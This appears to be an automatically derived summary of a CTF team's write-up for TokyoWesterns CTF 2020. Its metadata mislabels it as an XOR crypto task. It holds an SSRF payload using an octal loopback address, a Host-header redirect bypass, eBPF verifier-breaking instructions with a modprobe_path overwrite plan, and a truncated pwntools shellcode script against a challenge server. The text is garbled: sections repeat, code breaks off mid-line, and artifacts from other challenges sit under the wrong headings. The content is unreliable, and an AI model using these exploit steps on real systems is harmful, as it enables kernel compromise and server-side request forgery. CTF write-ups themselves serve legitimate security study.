# TokyoWesterns CTF 6th 2020

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3E3BEEB2071263B3`
> Repository: balsn/ctf_writeup
> Original path: 20200928-tokyowesternsctf2020/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200928-tokyowesternsctf2020/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 20200928 Tokyowesternsctf 2020
**Difficulty:** 

## Description

Decimal confusion http://urlcheck1.chal.ctf.westerns.tokyo/check-status?url=http://0177.0.0.1/admin-status <REDACTED_FLAG>

## Concept

Decimal confusion http://urlcheck1.chal.ctf.westerns.tokyo/check-status?url=http://0177.0.0.1/admin-status <REDACTED_FLAG>

## Objective

Reproduce the documented solution for TokyoWesterns CTF 6th 2020 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Angular of the Universe (flag 2)
- Extended Extended Berkeley Packet Filter
- IL
- IL (command 2)

## Tools

netcat, python, pwntools, file, gmpy2, pycryptodome, z3

## Phases

### flag_recovery: Angular of the Universe (flag 2)

Angular http determines the destination for http.get('/api/answer') based on Host: header Angular http follows 302 redirect <REDACTED_FLAG>

Documented artifact:
Host: my_server

my_server:
302
Location: http://127.0.0.1/api/true-answer

### analysis: Extended Extended Berkeley Packet Filter

Break the verifier Leak kernel address Create arbitrary read Traverse init_task to get current task Create arbitary write and overwrite modprobe path to "/tmp/x" chmod 0777 /flag get cat flag Exploit

Documented artifact:
BPF_LDX_MEM(BPF_DW,6,9,0),

BPF_MOV64_IMM(8,0x1), 
BPF_ALU64_IMM(BPF_LSH,8,62), 

BPF_JMP_REG(BPF_JLE,6,8,2), 
BPF_MOV64_IMM(0,0),
BPF_EXIT_INSN(),

BPF_ALU64_IMM(BPF_ALSH, 6, 2),
BPF_ALU64_IMM(BPF_AND, 6, 4),
BPF_ALU64_IMM(BPF_RSH, 6, 2),

### analysis: IL

Get arg0 address by "ldarga" leak return address which permission is rwx Use "cpblk" to write shellcode at return address and win import base64 from pwn import * r = process('./il') r = remote("pwn02.chal.ctf.westerns.tokyo", 23541) push_arg0_addr = b"\xFE\x0A\x00\x00" push_int64 = b"\x21" add = b"\x58" copy = b"\xFE\x17" push_8 = b"\x1e" push_1 = b"\x17" push_arg0 = b"\x02" assign_arg0 = b"\x10\x00" payload = push_arg0_addr + push_int64 + p64(0x10) + add + push_arg0_addr + push_8 + copy + push_

Documented artifact:
### smash
* Overwrite return address which in SSP with a heap address
* Put shellcode in heap address
* Because heap address is executable in Pin, overwrite return address is fine
* Win

**Expected:** return address which permission is rwx Use "cpblk" to write shellcode at return address and win import base64 from pwn import * r = process('.

### analysis: IL (command 2)

Get arg0 address by "ldarga" leak return address which permission is rwx Use "cpblk" to write shellcode at return address and win import base64 from pwn import * r = process('./il') r = remote("pwn02.chal.ctf.westerns.tokyo", 23541) push_arg0_addr = b"\xFE\x0A\x00\x00" push_int64 = b"\x21" add = b"\x58" copy = b"\xFE\x17" push_8 = b"\x1e" push_1 = b"\x17" push_arg0 = b"\x02" assign_arg0 = b"\x10\x00" payload = push_arg0_addr + push_int64 + p64(0x10) + add + push_arg0_addr + push_8 + copy + push_

Documented artifact:
### nothing more to say 2020

* Remote libc-2.27, fmt leak libc
* Fmt changed printf to system
* Input "sh" to get the shell

**Expected:** return address which permission is rwx Use "cpblk" to write shellcode at return address and win import base64 from pwn import * r = process('.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20200928-tokyowesternsctf2020/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200928-tokyowesternsctf2020/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
